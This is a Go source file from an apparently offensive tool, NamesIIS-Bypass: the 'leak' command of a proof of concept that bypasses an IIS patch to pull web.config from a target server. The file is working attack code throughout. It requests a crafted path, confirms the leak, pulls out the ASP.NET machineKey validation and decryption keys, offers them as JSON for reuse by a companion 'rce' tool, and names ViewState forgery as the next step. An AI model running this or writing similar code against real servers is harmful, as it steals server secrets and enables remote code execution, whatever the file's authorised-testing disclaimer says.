// leak 是非破坏性 PoC：仅验证 web.config 泄露链，不执行命令、不伪造 ViewState。
// 仅限授权安全测试。
package main

import (
	"flag"
	"fmt"
	"os"
	"strings"
	"time"

	"NamesIIS-Bypass/internal/bypass"
	"NamesIIS-Bypass/internal/httpkit"
)

const usage = `bypass-leak - IIS NamesIIS 补丁绕过：web.config 泄露 PoC

用法:
  leak --host HOST [--port PORT] [--proxy PROXY] [--json] [--dump FILE]

  --host   目标：IP / host:port / 完整 URL
  --port   覆盖端口
  --proxy  裸代理 host:port（absolute-URI / CONNECT）
  --json   以 JSON 输出 machineKey，便于 rce 复用
  --dump   把泄露的 web.config 原文写入文件（含敏感凭据，注意保管）

成功判定：响应 200 且 body 含 <configuration 与 machineKey。
`

func main() {
	flag.Usage = func() { fmt.Fprint(flag.CommandLine.Output(), usage) }
	host := flag.String("host", "", "target")
	port := flag.Int("port", 0, "override port")
	proxy := flag.String("proxy", "", "raw proxy host:port")
	asJSON := flag.Bool("json", false, "output machineKey as JSON")
	dump := flag.String("dump", "", "write leaked web.config to file")
	flag.Parse()

	if *host == "" {
		fmt.Fprintln(os.Stderr, "leak: error: the following arguments are required: --host")
		os.Exit(2)
	}
	portArg := -1
	flag.Visit(func(f *flag.Flag) {
		if f.Name == "port" {
			portArg = *port
		}
	})
	t, err := httpkit.ParseTarget(*host, portArg)
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	fmt.Fprintf(os.Stderr, "[*] target: %s://%s:%d\n", t.Scheme, t.Host, t.Port)
	fmt.Fprintf(os.Stderr, "[*] leak path: %s\n", bypass.LeakPath)

	resp, err := httpkit.Get(t.Host, t.Port, bypass.LeakPath, *proxy, 30*time.Second,
		[]string{"Accept: */*", "Connection: close"}, t.Scheme, t.HostHeader)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[!] request failed: %s (%s)\n", err, httpkit.ErrorName(err))
		os.Exit(1)
	}
	status := httpkit.StatusLine(resp)
	body := httpkit.Dechunk(resp)
	fmt.Fprintf(os.Stderr, "[*] status: %s\n", status)

	if !strings.Contains(status, "200") {
		fmt.Fprintln(os.Stderr, "[!] 非 200 响应，泄露链可能不成立（检查补丁状态/静态处理器前提）")
		os.Exit(1)
	}
	if !bypass.LooksLikeWebConfig(body) {
		fmt.Fprintln(os.Stderr, "[!] 响应体不像 web.config，可能未触发 path-info 长度重写")
		os.Exit(1)
	}
	fmt.Fprintln(os.Stderr, "[+] web.config 已泄露")

	mk, err := bypass.ParseMachineKey(body)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[!] %s\n", err)
		os.Exit(1)
	}

	if *dump != "" {
		if err := os.WriteFile(*dump, []byte(body), 0o600); err != nil {
			fmt.Fprintf(os.Stderr, "[!] 写入 dump 失败: %s\n", err)
			os.Exit(1)
		}
		fmt.Fprintf(os.Stderr, "[*] web.config 原文已写入 %s（含敏感凭据，注意保管）\n", *dump)
	}

	if *asJSON {
		fmt.Printf("{\"validationKey\":%q,\"decryptionKey\":%q,\"validationalg\":%q,\"decryptionalg\":%q}\n",
			mk.ValidationKey, mk.DecryptionKey, mk.ValidationAlg, mk.DecryptionAlg)
		return
	}
	fmt.Printf("validationKey : %s\n", mk.ValidationKey)
	fmt.Printf("decryptionKey : %s\n", mk.DecryptionKey)
	fmt.Printf("validationalg : %s\n", mk.ValidationAlg)
	fmt.Printf("decryptionalg : %s\n", mk.DecryptionAlg)
	fmt.Println("[*] 下一步：从匿名 WebForms 页取 __VIEWSTATEGENERATOR，再用 rce 生成 ViewState")
}
